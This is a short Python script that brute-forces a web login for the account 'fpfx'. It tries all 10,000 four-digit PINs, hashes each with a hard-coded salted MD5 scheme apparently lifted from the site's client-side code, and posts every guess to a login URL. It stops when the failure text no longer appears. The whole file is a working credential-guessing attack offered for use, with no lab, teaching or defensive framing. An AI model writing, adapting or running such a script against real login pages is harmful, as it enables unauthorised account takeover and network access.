import requests
import hashlib
import itertools
import string

URL = "http://m.com/login"  # update this

PREFIX = b'\xd4'
SUFFIX = b'\xc4\x6f\x57\x0a\x92\x42\x1a\x97\x38\xcc\x20\x23\xe3\x9e\xf3\x8f'

def salted_md5(password: str) -> str:
    data = PREFIX + password.encode() + SUFFIX
    return hashlib.md5(data).hexdigest()

# Verify your hashing works — check this against a known attempt in DevTools
# print(salted_md5("0000"))

username = "fpfx"

# chars = string.ascii_lowercase
found = False

passw = set()

for a in range(48, 58):
    for b in range(48, 58):
        for c in range(48, 58):
            for d in range(48, 58):
                psw = chr(a) + chr(b) + chr(c) + chr(d)
                passw.add(psw)

passw_list = [p for p in passw]

for password in passw_list:
    payload = {
            "username": username,
            "password": salted_md5(password),
            "dst": "",
            "popup": "true"
        }
    r = requests.post(URL, data=payload)

        # Adjust based on failed login response
    if "incorrect" not in r.text.lower() and "invalid" not in r.text.lower():
        print(f"[+] Username: {username} | Password: {password}")
        found = True
        break